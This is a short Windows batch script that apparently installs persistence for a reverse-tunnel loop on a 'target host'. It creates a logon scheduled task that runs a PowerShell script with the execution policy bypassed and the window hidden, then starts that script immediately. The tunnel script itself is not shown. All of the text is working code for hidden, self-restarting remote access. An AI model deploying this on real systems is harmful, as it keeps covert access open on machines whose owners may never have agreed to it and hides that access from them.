@echo off
REM Registers the reverse-tunnel loop as a logon task on the target host and
REM starts it immediately. Run once, as the user the tunnel should run as.
REM Adjust the script path and task name to your layout.
schtasks /create /tn RevTunnel-AutoStart /tr "powershell -ExecutionPolicy Bypass -NoProfile -WindowStyle Hidden -File D:\ops\revtun_loop.ps1" /sc onlogon /ru YOUR_ADMIN_USER /it /f
start /min powershell -ExecutionPolicy Bypass -NoProfile -WindowStyle Hidden -File D:\ops\revtun_loop.ps1
